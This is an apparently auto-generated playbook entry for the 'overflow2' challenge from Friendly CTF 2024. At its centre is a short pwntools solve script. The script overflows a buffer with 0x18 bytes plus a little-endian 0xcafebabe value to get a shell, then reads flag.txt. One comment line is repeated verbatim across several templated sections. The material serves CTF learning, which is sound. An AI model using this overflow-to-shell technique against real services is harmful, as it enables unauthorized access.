# overflow2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72C967BBD801AC04`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Pwn/overflow2/solve.py
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/overflow2/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

you dont wanna handle little endian on your own , there are automated functions p64(),p32(),p16()... p32(0xcafebabe) == b"\xbe\xba\xfe\xca" i got my shell now i get the flag

## Concept

you dont wanna handle little endian on your own , there are automated functions p64(),p32(),p16()... p32(0xcafebabe) == b"\xbe\xba\xfe\xca" i got my shell now i get the flag

## Objective

Use the documented overflow2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- overflow2
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

you dont wanna handle little endian on your own , there are automated functions p64(),p32(),p16()... p32(0xcafebabe) == b"\xbe\xba\xfe\xca" i got my shell now i get the flag

**Expected:** The script's inputs and assumptions match the target.

### exploitation: overflow2

Run the documented overflow2 script with challenge-specific values.

```python
from pwn import *

p=remote("localhost",5007)

p.sendline(b"a"*0x18+b"\xbe\xba\xfe\xca")  
#you dont wanna handle little endian on your own , there are automated functions
#p64(),p32(),p16()... p32(0xcafebabe) == b"\xbe\xba\xfe\xca"

# i got my shell now i get the flag
p.sendline("cat flag.txt")

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Pwn/overflow2/solve.py`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Pwn/overflow2/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
